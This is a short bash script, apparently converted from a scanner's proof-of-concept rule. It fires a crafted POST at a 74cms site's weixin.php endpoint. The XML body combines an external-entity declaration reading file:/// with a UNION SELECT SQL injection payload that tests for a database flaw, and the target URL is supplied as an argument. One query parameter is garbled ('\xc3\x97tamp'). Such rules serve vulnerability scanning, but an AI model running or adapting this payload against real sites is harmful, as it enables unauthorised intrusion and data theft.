#!/bin/bash
# Converted from pocs\74cms-sqli-1.yml

rand=$(( $RANDOM % (210000000 - 200000000) + 200000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/plus/weixin.php?signature=da39a3ee5e6b4b0d3255bfef95601890afd80709\xc3\x97tamp=&nonce=" "Content-Type:text/xml" "<?xml version=\"1.0\" encoding=\"utf-8\"?><!DOCTYPE copyright [<!ENTITY test SYSTEM \"file:///\">]><xml><ToUserName>&test;</ToUserName><FromUserName>1111</FromUserName><MsgType>123</MsgType><FuncFlag>3</FuncFlag><Content>1%' union select md5($rand)#</Content></xml>"
